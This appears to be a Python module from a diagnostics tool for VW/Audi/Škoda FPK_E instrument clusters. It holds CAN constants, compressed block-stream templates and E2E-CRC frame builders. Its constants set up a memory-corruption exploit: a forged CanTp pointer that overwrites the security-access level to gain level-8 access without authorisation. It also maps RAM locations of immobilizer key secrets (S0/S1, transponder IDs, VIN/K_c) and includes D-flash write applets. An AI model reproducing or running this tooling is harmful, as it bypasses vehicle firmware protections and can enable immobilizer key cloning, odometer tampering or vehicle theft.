"""VAG / Audi / VW / Škoda FPK_E (SW 83A, 1703, 1711) live CAN transport, level-8 access, RSCAN0 streaming & UDS 0x23 reader."""

from __future__ import annotations

import base64
from collections.abc import Callable, Iterator
import contextlib
from datetime import datetime, timezone
import hashlib
import inspect
import json
from pathlib import Path
import struct
import tempfile
import threading
import time
from typing import Any
import zlib

import can

from contitool.can.hw_applets import (
    _Rh850Builder,
    _emit_fpke_bfaselr_switch_subroutine,
    _emit_fpke_enter,
    _emit_fpke_leave,
    build_fpke_dflash_bc_applet,
    build_fpke_dflash_write_applet,
    build_fpke_swresa_reset_applet,
)
from contitool.can.transport import (
    BLOCK_SEND_TIMEOUT,
    FRAME_SEND_TIMEOUT,
    P2_STAR_WAIT,
    UdsNegativeResponse,
    UnexpectedUdsResponse,
    _acquire_win_timer,
    _checked_response,
    _release_win_timer,
    _tune_slcan_bus,
    positive_prefix,
)
from contitool.core.fpke import (
    EEL_MARK,
    FDL_POOL_MAGIC,
    FDL_POOL_MAGIC_120MHZ,
    FPKE_BFLASH_ADDR,
    FPKE_BFLASH_SIZE,
    FPKE_CFLASH_ADDR,
    FPKE_CFLASH_CONTROL_PREFIX,
    FPKE_CFLASH_SIZE,
    FPKE_DFLASH_ADDR,
    FPKE_DFLASH_FBL_RSAKEY_OFFSET,
    FPKE_DFLASH_FBL_RSAKEY_SIZE,
    FPKE_DFLASH_ICUS_OFFSET,
    FPKE_DFLASH_SIZE,
    FPKE_EXTRA_ADDR,
    FPKE_EXTRA_SIZE,
    FPKE_UFLASH_ADDR,
    FPKE_UFLASH_SIZE,
    aes128_cbc_encrypt,
    analyze_fpke_dflash,
    analyze_fpke_extra_area,
    build_fd11_proof,
    eel_append_records,
    eel_faci_word_mask,
    eel_parse_pool,
    eel_read_record_any,
    extract_fpke_eel_updates,
    fpke_eel_layout,
    fpke_extract_dflash_ident,
    fpke_support_info,
    is_fpke_dflash,
    normalize_fpke_dflash_for_faci,
    summarize_fpke_dflash_changes,
    validate_fpke_extra_area,
)
from contitool.i18n import tr
from contitool.progress import NULL_REPORTER, OperationReporter

# ────────────────────────────── CAN Identifiers & Constants ──────────────────────────────

FPKE_UDS_TX_ID = 0x714
FPKE_UDS_RX_ID = 0x77E
FPKE_STREAM_RX_ID = 0x6F1

FPKE_ARM_ID = 0x1BFCA2EC
FPKE_BLOCK_ID = 0x1BFCA2ED
FPKE_ARM_RESPONSE_ID = 0x1BFCA2EE
FPKE_CF_CH9_ID = 0x17FA0E14

FPKE_NATIVE_INTERFACES: tuple[str, ...] = ("slcan", "gs_usb", "socketcan", "pcan", "kvaser", "vector", "canhacker")

# SW 83A (83A920700E, SW 6181) block-stream & CanTp channel-9 addresses
FPKE_BLOCK_BUFFER = 0xFEDE7820
FPKE_CANTP_CH9_PTR = 0xFEDE97F8
FPKE_LEVEL_ADDRESS = 0xFEDF3113
FPKE_FORGED_PTR = FPKE_LEVEL_ADDRESS - 6  # 0xFEDF310D
FPKE_POINTER_FRAME = (FPKE_CANTP_CH9_PTR - FPKE_BLOCK_BUFFER) // 8  # 1019
FPKE_REQUIRED_LEVEL = 8
FPKE_DEFAULT_FRAME_DELAY = 0.00035  # 0.35 ms per frame (1022 frames in ~0.358 s)
# ponytail: ~93 host frames per 64-B block + ~2700 fixed => 128 blocks ~ 15k frames (~1.5 min) at VAS 6154 pace, well
# under the ~41k frames after which VCIs died mid-transfer. Raise once long VCI writes are proven on the bench.
FPKE_SLOW_ADAPTER_MAX_BLOCKS = 128

# SW 83A MPU SX RAM applet & RH850 peripheral addresses
FPKE_APPLET_ENTRY = 0xFEDF1800
FPKE_SOURCE_PARAM = 0xFEDF1900
FPKE_RESULT_ADDR = 0xFEDF1A00
FPKE_RESULT_SIZE = 260
FPKE_BC_RESULT_SIZE = 268
FPKE_MARKER_ADDR = 0xFEDF1B00
FPKE_SAVED_MPUA3_ADDR = 0xFEDF1B10
FPKE_SAVED_RETURN = 0xFEDC3B78
FPKE_CALLER_RETURN = 0x0009CF0E
FPKE_CALLER_R29 = 0xFEDF31C8

# SW 1703 / SW 1711 (5E0920790A, VW / Škoda FPK_E) block-stream, CanTp ch-3 & MPU[1] SX RAM addresses
FPKE_1703_BLOCK_BUFFER = 0xFEDEBEB4
FPKE_1703_CANTP_PTR = 0xFEDEDCD4
FPKE_1703_LEVEL_ADDRESS = 0xFEDF5A1F
FPKE_1703_FORGED_PTR = FPKE_1703_LEVEL_ADDRESS - 6  # 0xFEDF5A19
FPKE_1703_POINTER_FRAME = (FPKE_1703_CANTP_PTR - FPKE_1703_BLOCK_BUFFER) // 8  # 964
FPKE_1703_APPLET_ENTRY = 0xFEDF4400
FPKE_1703_SOURCE_PARAM = 0xFEDF4500
FPKE_1703_RESULT_ADDR = 0xFEDF4600
FPKE_1703_MARKER_ADDR = 0xFEDF4700
FPKE_1703_SAVED_MPUA3_ADDR = 0xFEDF4710
FPKE_1703_SAVED_RETURN = 0xFEDC3978
FPKE_1703_CALLER_RETURN = 0x000AA714
FPKE_1711_CALLER_RETURN = 0x000AA748
FPKE_1691_CALLER_RETURN = 0x000AA6F8
FPKE_1703_CALLER_R29 = 0xFEDF5AC8

FPKE_STACK_SCAN_START = 0xFEDC2000
FPKE_STACK_SCAN_END = 0xFEDCD000
FPKE_STACK_SCAN_CHUNK = 0x100

BFASELR_ADDR = 0xFFC59008
IDAUTH_ADDR = 0xFFA08000
IDST_ADDR = 0xFFA08010
RSCAN0_BASE = 0xFFD00000
WDTA1_BASE = 0xFFED1000

# Immobilizer RAM slot buffers (populated by 0x13FB1C / 0x13FCA0 when a working key is recognized)
FPKE_83A_RAM_S0_ADDR = 0xFEDF2D44          # 32 B: S0 (16 B) || S1 (16 B) on SW 83A (0x13FB1C)
FPKE_83A_RAM_SLOTS_FLAG_ADDR = 0xFEDF2D79  # 1 B: bit 0 = Slot A loaded, bit 1 = Slot B loaded (0x03 = both)
FPKE_83A_RAM_RECOG_STATE_ADDR = 0xFEDF2D2E  # 1 B: 2=reading, 3=learning, 4=recognized, 5=rejected
FPKE_83A_RAM_LAST_KEY_ID_ADDR = 0xFEDF2CB0  # 4 B: last transponder ID read by LF coil
FPKE_83A_RAM_EEL67_ADDR = 0xFEDF29E8       # 37 B: RAM mirror of EEL 0x67 (key IDs + allowed/learned) on SW 83A
FPKE_83A_RAM_EEL68_ADDR = 0xFEDF26DC       # 76 B: RAM mirror of EEL 0x68 (VIN, K_c, flags, mode) on SW 83A
FPKE_83A_RAM_EEL69_ADDR = 0xFEDF1E2C       # 32 B: RAM mirror of EEL 0x69 (S0 || S1) on SW 83A

FPKE_1703_RAM_S0_ADDR = 0xFEDF5650         # 32 B: S0 (16 B) || S1 (16 B) on SW 1703 (0x13FCA0)
FPKE_1703_RAM_SLOTS_FLAG_ADDR = 0xFEDF5685
FPKE_1703_RAM_RECOG_STATE_ADDR = 0xFEDF563A
FPKE_1703_RAM_LAST_KEY_ID_ADDR = 0xFEDF55BC
FPKE_1703_RAM_EEL67_ADDR = 0xFEDF5306      # 37 B: RAM mirror of EEL 0x67 on SW 1703
FPKE_1703_RAM_EEL68_ADDR = 0xFEDF52B8      # 76 B: RAM mirror of EEL 0x68 on SW 1703
FPKE_1703_RAM_EEL69_ADDR = 0xFEDF4A58      # 32 B: RAM mirror of EEL 0x69 (S0 || S1) on SW 1703

FPKE_STREAM_CHUNK_BYTES = 1024  # 128 x 8-byte CAN frames (~32 ms paced burst: ~26 KB/s, 3.6x watchdog margin & SLCAN-safe)

# MQB AUTOSAR NM wakeup frame (29-bit) to wake solo bench clusters after silent J533 FBL upload (#191, #222)
FPKE_NM_WAKE_ID = 0x1B000010
FPKE_NM_WAKE_DATA = bytes.fromhex("1040000000000000")

# Keepalive frames (2 ms apart, ~200 ms cycle; 0x3C0 KL_S+KL15=0x03, 0x663 group 5 master for MFL 0x5BF)
FPKE_KEEPALIVE_PATTERN: tuple[tuple[int, bytes], ...] = (
    (0x3C0, bytes.fromhex("00000300")),
    (0x663, bytes.fromhex("0000000e00000000")),
    (0x585, bytes.fromhex("0000000000")),
    (0x3BE, bytes.fromhex("0000000000000000")),
)

# CRC8H2F (polynomial 0x2F, ROM 0x1919C4) & E2E Data IDs from ac-can-matrix.md / can_drive_plan.py
_CRC8H2F: tuple[int, ...] = tuple(
    (
        lambda c: [c := (((c << 1) ^ 0x2F) & 0xFF if (c & 0x80) else ((c << 1) & 0xFF)) for _ in range(8)][-1]
    )(i)
    for i in range(256)
)

FPKE_E2E_DATA_ID: dict[int, tuple[int, ...]] = {
    0x31B: (0x67, 0x8A, 0xAE, 0x22, 0x4D, 0xD0, 0x51, 0x80, 0x5C, 0xB9, 0xCE, 0x1E, 0xDF, 0x02, 0x2D, 0xD4),
    0x040: (0x40,) * 16,
    0x0FD: (0xB4, 0xEF, 0xF8, 0x49, 0x1E, 0xE5, 0xC2, 0xC0, 0x97, 0x19, 0x3C, 0xC9, 0xF1, 0x98, 0xD6, 0x61),
    0x3BE: (0x1F, 0x28, 0xC6, 0x85, 0xE6, 0xF8, 0xB0, 0x19, 0x5B, 0x64, 0x35, 0x21, 0xE4, 0xF7, 0x9C, 0x24),
    0x3C0: (0xC3,) * 16,
    0x65D: (0xAC, 0xB3, 0xAB, 0xEB, 0x7A, 0xE1, 0x3B, 0xF7, 0x73, 0xBA, 0x7C, 0x9E, 0x06, 0x5F, 0x02, 0xD9),
}


def fpke_e2e_crc(can_id: int, data: bytes | bytearray) -> int:
    """Compute VW MQB E2E profile 2 CRC8H2F over `data[1:]` and `FPKE_E2E_DATA_ID[can_id][counter]`."""
    c = 0xFF
    for b in data[1:]:
        c = _CRC8H2F[c ^ b]
    return _CRC8H2F[c ^ FPKE_E2E_DATA_ID[can_id][data[1] & 0x0F]] ^ 0xFF


def build_fpke_drive_frame(
    can_id: int,
    counter: int,
    *,
    speed_kmh: float = 0.0,
    rpm: float = 0.0,
    temp_c: float = 90.0,
    distance_m: float = 0.0,
    kl15: bool = True,
    circ_mm: int = 2000,
    teeth: int = 43,
) -> bytes:
    """Build one verified MQB bench frame for FPK_E (`0x3C0`, `0x31B`, `0x0FD`, `0x65D`, `0x107`, `0x3BE`, `0x640`, `0x647`, `0x040`)."""
    d = bytearray(4 if can_id == 0x3C0 else 8)
    if can_id == 0x3C0:
        d[2] = 0x03 if kl15 else 0x00
    elif can_id == 0x31B:
        raw_spd = max(0, min(0x7F7F, round(speed_kmh * 128.0 * 1085.0 / circ_mm)))
        d[2] = (raw_spd & 0x7F) << 1
        d[3] = (raw_spd >> 7) & 0xFF
        pulses = int(distance_m * 1000.0 / circ_mm * teeth * 2) & 0x7FF
        d[5] = pulses & 0xFF
        d[6] = (pulses >> 8) & 0x07
    elif can_id == 0x0FD:
        raw_v = max(0, min(0xFFFF, round(speed_kmh / 0.01)))
        d[4] = raw_v & 0xFF
        d[5] = (raw_v >> 8) & 0xFF
    elif can_id == 0x65D:
        d[2] = teeth & 0xFF
    elif can_id == 0x107:
        raw_rpm = max(0, min(0x0FFF, round(rpm / 3.0)))
        d[3] = raw_rpm & 0xFF
        d[4] = (raw_rpm >> 8) & 0x0F
    elif can_id == 0x3BE:
        d[4] = 0x80 if rpm > 0 else 0x00
    elif can_id == 0x640:
        d[2] = max(0, min(0xFF, round(temp_c + 60.0)))
        d[3] = max(0, min(0xFF, round((temp_c + 48.0) / 0.75)))
    elif can_id == 0x647:
        d[0] = max(0, min(0xFF, round((temp_c + 48.0) / 0.75)))
    if can_id in FPKE_E2E_DATA_ID:
        d[1] = (d[1] & 0xF0) | (counter & 0x0F)
        d[0] = fpke_e2e_crc(can_id, d)
    return bytes(d)


# Steering-wheel MFL buttons (0x5BF MFL_Tasten_Kon_01, requires 0x663 group-5 master; ac-mfl-buttons.md)
FPKE_MFL_BUTTONS: tuple[tuple[str, int, int, str, str], ...] = (
    ("ok", 0x07, 0x01, "OK", "OK"),
    ("menu", 0x02, 0x01, "Меню", "Menu"),
    ("up", 0x06, 0x0F, "Вверх ▲", "Up ▲"),
    ("down", 0x06, 0x01, "Вниз ▼", "Down ▼"),
    ("back", 0x01, 0x01, "Назад", "Back"),
    ("assist", 0x04, 0x01, "Ассистенты", "Assistants"),
)

# Prepared CAN frames for the cluster CAN control panel
FPKE_CAN_PRESETS: tuple[tuple[str, int, bool, str, str, str], ...] = (
    ("kl15_on", 0x3C0, False, "00 00 03 00", "Зажигание — включить (0x3C0)", "Ignition — ON (0x3C0)"),
    ("kl15_off", 0x3C0, False, "00 00 00 00", "Зажигание — выключить (0x3C0)", "Ignition — OFF (0x3C0)"),
    ("mfl_master", 0x663, False, "00 00 00 0E 00 00 00 00", "Разрешение кнопок руля (0x663)", "Enable steering buttons (0x663)"),
    ("mfl_ok", 0x5BF, False, "07 00 01 00", "Руль — кнопка OK (0x5BF)", "Steering — OK press (0x5BF)"),
    ("mfl_menu", 0x5BF, False, "02 00 01 00", "Руль — кнопка Меню (0x5BF)", "Steering — Menu press (0x5BF)"),
    ("mfl_release", 0x5BF, False, "00 00 00 00", "Руль — отпускание кнопки (0x5BF)", "Steering — button release (0x5BF)"),
    ("rpm_idle", 0x107, False, "00 00 00 0B 01 00 00 00", "Тахометр — 800 об/мин (0x107)", "Tachometer — 800 RPM (0x107)"),
    ("rpm_3000", 0x107, False, "00 00 00 E8 03 00 00 00", "Тахометр — 3000 об/мин (0x107)", "Tachometer — 3000 RPM (0x107)"),
    ("temp_90", 0x640, False, "00 00 96 B8 00 00 00 00", "Температура ОЖ — 90 °C (0x640)", "Coolant temp — 90 °C (0x640)"),
    ("ec_reset", 0x1BFCA2EC, True, "06 00 00 00 00 00 00 00", "Сброс графического канала (0x1BFCA2EC)", "Reset display channel (0x1BFCA2EC)"),
)

FPKE_ARM_FRAMES: tuple[bytes, ...] = (
    bytes.fromhex("011104000000ffff"),
    bytes.fromhex("020000000000ffff"),
    bytes.fromhex("0301000100ffffff"),
)

# 8192-byte (1024 x 8B) CAN-descriptor-preserving block-stream template for SW 83A
FPKE_TEMPLATE_SHA256 = "c07cd47319d590880654b43f0bc82596225c4086fbfdb1474206a09f4ce2efd6"
FPKE_TEMPLATE_B85 = (
    "c-rllOKclO9L8tkXVVZnBBbGwCJi+XA<#g>yU^kmC{T(62^44`K!5-NLMad+b_@-\n"
    "Wq8<<+R3s!g^iUxV91!AwL=KhcfkT8ia0oaDRDo2f5kknQ=?=3m`<u@;d8k+sWLEZmJHMU({%3b~zTFjKrL2^d^8YPWVr})YP+X~\n"
    "|@Uf6E47=7arb5=*@9yPoyKBR1ZMCs}c7@+<tgx&W;!LGh`-\n"
    "BLq^?}i!&1g%NrR#kOXRr2v!wxIv#q%ee;N31eVzE{yi$KE4R*2sN&U!{MuVGLzbtthl=(L+ttg|y}vrxk6$4-\n"
    "|urV7UkD;9t}yA+GAFXUMVc_veOo)O4pD5d984Q#?@{yeLN{vAr`{R=}MCR2JJ&VW3ptvovld9H^3<*0u_=tF&4??VW3=}han)Bx\n"
    "K-Y!&1(nAUTNLf^;JR^J_F^}QZO-\n"
    "Y1ZYRn7waHL(WJKN4F5`VV4_prd0tI~#Ndv2#FgCw4CA0b=KY&Jb$?{SmRXpuZy44EhIREud$Ktpi<?(OE0#He%<4-\n"
    "bQRa=zd}`(4)jI0DX{H9P}5&+CWbcyAbqoV(p;Auj%X}><_UH&|8RI40<=QOF)kh+W`7~Vx6ErCw3|5?}%Ln`d4BbLHl3VSr?8SV\n"
    "wZ#7MC=OCyNF#0dM~l7K)*xmYS5n%y9V@8V%LKHh1e$C*r&7W@IEDWJ?2boGw2>-TR;yJy8-\n"
    "k8VhPZPiERaagxEIFGsJELJxA;&oD;`&b~BC-\n"
    "V%tF{iQNKvh}f;5Cy3n!`Vg@lpeKpl4tko{PS81GcYv;cLuX067m0OaUc~MMJxJ^>(Bs5<(Eo__qW=-\n"
    "Q8~u;iJ?MYLcA@{hsk3`=-XnG&jsar#qyG`xjs8ch5B-nW1L%Lm9z_2m){p*2>>>2Ow{-\n"
    "R}dJM5g@O~pUfX62GDEc3<$I$<XJ&yiIY!LmA*c0e~#GXX|o6y-)=zqk9aBd^^G+t+7&!GPidlvnV*f9DZvFFhLi0wiDBlbM{-\n"
    "+rC#MgJrA0{RHC7xA7V_7cV?HiG^~>}B*nVy~e85qlN=kJu<~ysfho`X8}0`X4cg^A|CrRH^9utIy}9;=Ptu8MX{8DV!gCM4Bh%s\n"
    "c**?(>xQgS7z}!@cnbcnQ!Dm;!kRAnoad?kg?}JFZ`?(##DcD>{KLoLYgPa$DP%W*=@JXxDOC!;X2EcS!qgXhH_acv)INg6?R|=r\n"
    "@f}Ju6e$FdKVb0owolRo|E<v?;o?@NekJ_NZ3)eWrHPq#e43+`q)0bA@SktW*#bwDu%i?C7x?qzAW*)>0W29F@>3xVwslYZ=Y73{\n"
    ";1iX>h^_3GNGfQ&yC*qeN2B3ma^zHiONkzwWlLUs|YWf>nP_fiw<d4CUc{b*Zp5F-\n"
    "gnc&AaQ0M@7rMhIZyQ1y`E@jazCm}$!0TSzT1}jOYSKX9E`ukIYLHFa!Z?Al6CM^xqLY|f23h|uw<P1a6|DxN~iU6l(%owEIaTFZ\n"
    "4pKPsDxHqp!or&?IB9;XV9R;{gvv{B5o8#5sVTw0-_sQuA=B@%>P68L?z~smBm{8+OkU7oV7UhhT8U?g8cK8p!+L@g3d3$-\n"
    "C&iVs&k8u%a?d87FR|6$AYoAKNee-BP&uJi9{CpmbB)B=>>b|@kn;T`~D5}DM6<\n"
)
FPKE_TEMPLATE = zlib.decompress(base64.b85decode("".join(FPKE_TEMPLATE_B85.split())))

# 8192-byte (1024 x 8B) CAN-descriptor-preserving block-stream template for VW/Škoda SW 1703 / 1711
FPKE_1703_TEMPLATE_SHA256 = "8f567634e79fff8d60867c629bf9a81361510482c84090edfb93d43a2017a95c"
FPKE_1703_TEMPLATE_B85 = (
    "c-rlmUu+ab9LHyGx7Xg$>$TTX3aCY(6e=ou6j70u(kg0&R$E0x<xjzaRV$((V!4n$)Wio9{}iH$Xn4TH5KN5vfRSj`QUOWyf\n"
    "du6GP?ZN08e+_u!mcyBd)M!NdzFHKB=Eaz=R5n^{q64T+<fPzc@v}6jjK0wh^uimuErG^nsy>nl_Bl-OwE_vci7(N6W+R8YR\n"
    "PleIcifxRxNdWj@)wdqn%l@Ec)iSX?(4Ve4z(I5h3#AzOoD<6q_koGLK&6B&~N@onleLW=55BAEz>$vPH7wi5ZgVvYhXC&g)\n"
    "R;`EqUMmrP|?=(3$~y-dkuI?>ti(L0LmOR_fkOp@gSJ4P%d<tW|BnUJi)h>0Ru^;J3hlFwJr<$b<v)h=PDU1mt8%XSG1e^yY\n"
    "oi)z#YA>LK2R<Z(7t&dj?y-q%dDnrpu_3X`(<ySd50}-eE+<m@w$!d51WEGn+GboP<tLsIa>+O)t*s6<&(6wxNUQn?-hwW9Y\n"
    "N|*1(&_+oXfc8An<!#Rh^qW87`BdbC&i&TQ3P4XMHX8H-Vuhfah>ZaqBUS|ZJz`@)e?e><=%0y=2i;HX8qnF_dD*p~rxLpkb\n"
    "TzSJ(94KT0KJ*m^`N&An+W<-Vv|50CN>%LAH+&PXMOKwQ!odyQqYyerh;BdY#Qi|#L7UwMeGL9dx%X3eSp}FpidCH3AEAeWj\n"
    "EvdA~pl`9AdYCUQFy((CdjsLBBz4Cg_iem4ogkHVbqgvD>h+-^*s>cZ1mNcpR}iKsOM(6Lc%FIiO!Bb{FVf#O8wTB31#qmsl\n"
    "m})5PZCIMm~1RrpSb%?DjatQvF+u^P}F#O?;Ylh{3=_YqqF`WUf$K_`gahhzQ^UUonBe`2+$i9G<inb<<m?Zg&=-a)Jm^j>2\n"
    "1ppOuH5dDwXL+F18ysQDo8e)yu?!+EO|0DJY`X8~y=zqi>MgJqV1pSZLW9WaxmZJY1^s>isTqpJf_HklQqW=+FhW<xvIr<;5\n"
    "73hD&R-*qAYeN4cwhI04ke97S|0DJkjwi&Lv2BU1LH{GR7X6Rd)98Q1TG0Q9J%j#7>{;}`AHD23^gm*)ICc|z9{Vw|b?AS@U\n"
    "O@jNwjTYD*o)|Y#9l)GBenr6hrMhg`X8~E(f^2T!ZCx`E7*R-HlzO$dlmhUSR48uF$?{V*!hL73;6NqQ$HCs`)Ak%i&)q$Ol\n"
    "|13|NX??udH*vSZ}c@=jbteJWQtVS7}W7$J%lxoH%KjCx_45@4aTdd!{p~FbCV)8i-q_Wto|YxMjuhoMFerkw$h=Uh&zEX&h\n"
    "m$GOGX8dfKwP*s?9Dbp+?Gt#Fp3a)wP-*C^g}yUP1^vu29z{mzWcINx;+`A*WzD<*uFX1?dXU*2O1Gj55C6v5!`Q5PZYFYTW\n"
    "cZ;WMjclYgaerZ>nn&dsgvW7gS&@S2XQ_h7*5*1mO&3c-3);Q;s=B2rFO<c}Vk>RYf4Zd`DByiWKg!sS}4f9k_&m9x87x|KF\n"
    "Vtu8FzpWNZ3I;gAS)_`IUdu`xntZm~@eL7aV%x|bt<`<WF_o>tvvS~efVMVIJ=Y!w&9wdEjPoir`*kKu;nBzj_X&^UV=xb2!\n"
    "Bd;*IX22UG`f#;R~an1gAS#acc;D7Yx!5uCtrR8R!aK_%fC%h2keg~YnrU7RWxIm@Vi?&<af4Iy-<Z;?sLP7(?v;1NvRC^x5\n"
    "Qs6YyVeIkXz81mIhOM!@+PktPTH_`E^O$9Lc`_8bzXcRzS|l`=#os35et6{V5hmGiUc-+_p*ujqbW^t#F2l5m;vOe>Qb64@e\n"
    "!QJIUXkUHIGnnzha4iSmIj`^Ii+H1vV^_SaS%?ftN)veXc<DTbK6t5B?oY_flU4Ve@Ae4?8^$yQo4`rz`TtLE0K^5Am&M&xI\n"
    "jysV+ykCT->&e?LDEtHe<58J+({{\n"
)
FPKE_1703_TEMPLATE = zlib.decompress(base64.b85decode("".join(FPKE_1703_TEMPLATE_B85.split())))

# 8192-byte (1024 x 8B) CAN-descriptor-preserving block-stream template for SEAT/VW SW 1701 (5F0920790A / 2G0920790A)
FPKE_1701_TEMPLATE_SHA256 = "d0e9a0daa27aa96662bf1337766cbb12843e54efba1a76a975da9be7e9052c38"
FPKE_1701_TEMPLATE_B85 = (
    "c-rllUu+ab9LHyGw|Ccnch{qqf`3|sQmkmvYY`EplvYtIw%Suv)LKysR;^mKR%|b(519C1;-7*su`xU#F$5E1d;ld{"
    "wIE^>eJ~NZJ~YaMhK3k(rm*YmpKHJSy%t(RYZLmr?Cp2wvopIpGdthe5n?uGV>T}2P?Y07bDypJ;Zr=xw0<kiBizT%"
    "UP<OP^O&2HWSHj%<Q57?y8UvW|Mf9ldrcK#p(<HnnJ&{x(u6QsnPkaw)JnUAI)~MoETUOVtF-UqWSYHimMobuO)^#P"
    "*Lv-I+su5Pkj1=`nI)`u*iN{fPcm7Y=&t|hU6UQK*q{&{@|h&dhI=_m_hLq-YO{o7A<fnv$uiAn58BV3+j~q`zfwg|"
    "c>Njj*@H5zG#Y)+WXmKI1BQ_}vPgtvKCfA+*^zGZ`D!Ga<6I|Q=JUbxHTAlm&kyz4)$6X$bn{+v?0e~vOsiByj?k1$"
    "S!Nd0%f4QBz2rdO_yw35VbFgQn*%!Zjhp3yUP|mD(Cdihf!;)HF6bDse9-R`n+N)HV)H@&OzdLNL&Poto%OAoT?%>$"
    "vCBYL5i0=QK&%k-R$>c4Zzpy+=ue3)1l><;5$HdO6@m7D=Vpts3}VHgD~K%ty^+`zpxcO*fPS0Um7w<$TMGIxv8zBI"
    "Cw4Vxt<TL$vAu{b1HFpaHJ~>TyB2gSu?XlliIsu=m{>XJK4Qy34-&f$4-UH73Vb(+U61DxTM4?J*bSgth^+$s2C*AK"
    "?;>^+=w4#0K@SkC0DX$s8XSiXxmhK)39+@HYl&5XZYEX@dK<BuLGL7X3+MyH)`31s>{ieTVz=R#|Gk^tj{Tol4QgU{"
    "fNmnT9&{J6J3;pls|CG}SRMKwvAfX!h~16;ci7G9ajYR0#d;@p5BeXmd(r=hZ9xAcb|3m5vHQ{gh&_P*M{Fbd-w$r~"
    "Adc(A9>P9O>|yjjVh!kj#2!KaBi4xiN9<AbKVqBE|A;+?{&&R99!LKp_5_Y6#G0^fiET#zBen(okJyvwf5e*6|A;+>"
    "{zvR-^uHh7>>2bwVl6m!6MGi>F|p^+|A;-0{zt48{g2oS=zqjsME@i95+3xsSsVHvv6s>Rh_&OGLF^T*KVn<a|A@Vc"
    "{zt3>{g0S|{zvTGLRAHPJbDzxJV-mA-?FiwwbPZ<Yo9sez?a6PFE&u1%Q<??8V{4j51Ga2^3Uiz9ZZ}s^b_NkJLJA*"
    "os-j^ROqAiZ4Ac^-7s`tB5oLQ%rowoIMK+;&nY<DInfE0RYJ%Aw45@mF4oXFvW{TiwGs5&Dll$gwNdew(^WpOs?{fU"
    "4B0a>?OfM6WSfjJuPFR%jQO6^zMP^9J#L68ij0gsnNv{gZ(W}hw8eaVeS>@LFYVPQ7rM_djFiU|%Cs#%1<pqy5#gUP"
    ">uJVWW70+H({tyFn8^`x*11L--5Cj-^)PVGHD*r_&CRwJ`D*t3WEAKzeXuz3uhC4Wf&muVi&U}Xy4*y=a|X73Vnwt#"
    "jU2Pbq0-b2(9z+p3u_$I$LtrU?WR<$=1lHK(-cq&aAl+eC@J|BDu=J&Ix2IW8%e!d>ea_j=MI`mXLhHZ=1?x6Us%rR"
    "8s&db{x?ePw|<I9mz!#>uxaCj*V)EGUV9rk&NIU+)0}YQv7)G`s91*lFY*@4qyMclXi7T29KnoWFsP)yGQ+J$Q^t~>"
    "mGMdY&Vnz>tM~hM@Ak`9Xj+~w+hJ%@`9~)}qn`!dsefxmf`)We)>bghj0u#IE2>mKtSy1l%MNK5{?3ZL-w#%AX(~^Y"
    "5APqG*B;f>;rNc%8-E@6@K8muCSr><5!#g}Hiz4-@2`|Op~oZo=$DMYI(ZIl{mhP_S`XyUns09bd&>?4{sV;|i^2"
)
FPKE_1701_TEMPLATE = zlib.decompress(base64.b85decode("".join(FPKE_1701_TEMPLATE_B85.split())))

FPKE_4320_TEMPLATE_SHA256 = "d2ce147c17e08f94e069d9b5153a82d2126e0103b0f5ca7f45fb375f16db168d"
FPKE_4320_TEMPLATE_B85 = (
    "c-rlmZ){y-"
    "9LJxh_pjUPz5Syb*0rivr~b6lVi>EtVVG%YDOyU0VW=sJX>agiFT7Z0u@MO`M3BAM3lT3Q7U8xiYVpF0O)FWJNhE"
    "7T<jS`5c+Q{OexGl9^>&$R=<lZIe9!qjf6nvgJl}Ipg;<D%Scv~`<cXz`L!p3H<>5miA*FLx%8`)0_j{=_$KGCMa"
    "@%>Fd~QmWr#GkSzn!h`zZTZ}@E1Q>PQrd6q6r~Nw5-"
    "*Y*{nLl?0OPzp)DS3vRRc|dmv$7r4YXb+<k{;nT$cre0sk+=;rIwtiC?xuu#Iis`Vb*0riD7v)lZ0>w)by+XJjnv"
    "mmr#nA%VX^&O`A?5JyNd&6e_l+HJ%lzpyPGrQwr(T1HitJKW*nNLJTFdQisqDY_1_qk=R)GSu*=u)4~mk)i`o-"
    "+F^3T^03nQe$cpKVK-eHMm(*_|@`r2xiZC}oaAvE7DZw+#n1^S|iR=X|n2gNV(FTqXuJOZarV{4!s&QkZc|1}E#Y"
    "<22AKh?RkECAJ8353$9dUm<on==X@70s3=dXM!FhwgmJsV&!;ULnd1ax{+7~=w@P-pf?da3-"
    "nfERiNJ?b~fm}#HvB>Cl&{tCUy?!(l1R`1G=8rGSKUYoeO#+v0BhC6FU#|+r-"
    "WX{Ry!PK>tYWLeRexs{<YT%4GFeH?ifQ*Alx3^af%Lpp(QJLBC1tV$dHGy9D$P#4ZIrPHY9}g0D?>8ICit%R#Rpb"
    "_M7zVk<#!A$BF`UBs>e{UNbcpht)`f&P`))u6+}CQINwMQk;ePizh74r14U?jv?B=pDqa1HFgXTF}G9t_OXX*bSi"
    "l-<a%1T)&8|!?7fG6X<qg>p}MtyBYL0V$Gm;6KerIMC=yO2Z`N^2j7~k6}^I38{Rj>Zo@K&-"
    "H!f8tR4N2*d6G9#O_4@BX$@1AF&SfKVqHef8UwxZd{{?-"
    "Gk#rtPA~**uCg~#O_1?Bi4=nM{EQ7AF=z<|A;++{x@Q>2hk6RZNz(n*h83(*u&_5#2!KaBen_skJzK=f5aX`|0DJ"
    "|`rr2^>p}k`_5`j&#5UuY5PK5+k617IAF-#<|A;+}{zvQ?^gm*K=zsf6_AL4zvFC8jC-ywfe_~ru6MF&uk61tYA2"
    "EggM{F*`=M(VCnP<PDO6TS61S74iqw4tJz-"
    ";m)qt4EfQ?KstGmd?#aw&hWk*C7a&;ChgUS*0Ow~Mj#MhzT~rjID=NcM8a%{p70oJntSwkF3>9UWDcQdTHEs?;dv"
    "$-36&8U>4sDrQR4mSb79bo@upG389%t^w!WcJiuKH0-_pW-Y9_O}y$&rnj7K4T;ys-6uW&3C<^}$7Gu4mCBE%d5-"
    "kPm(N(j8dYMRM&y?d@=kuKBL|9J3iTyJL!#3wy>nmOOrq43ZW40Nnq7D@3aJv|c{7e`#+Y@HbL0tfF30^Jk67IOw"
    "l_IR+?6Nu9TA@RomOuxD|bIuiV;;|C9Unt(toPWSqcY3uXJljX1+n{K9o*B%88$tq6DSLoShg5BZZhYout9T^jb9"
    "<B{qmDCCF*c2q;||*UEJ<&28p1OZXz5J$B_b#68~4k#yJpx~Vr#f4?~=9RIPbfAJ>!&xBm~IlmG;qq_CBL~pybKE"
    "?S-v0NWXeVqBu=$|2i-rsa6=>AO{m)Q~2=e#g+_Na-"
    "+Yjo&sJQ%O>$K&&3B8fmC;w}f${_jRK5{*XXY^`X~yZdv#h0{%=b9%e~1uE}zX#"
)
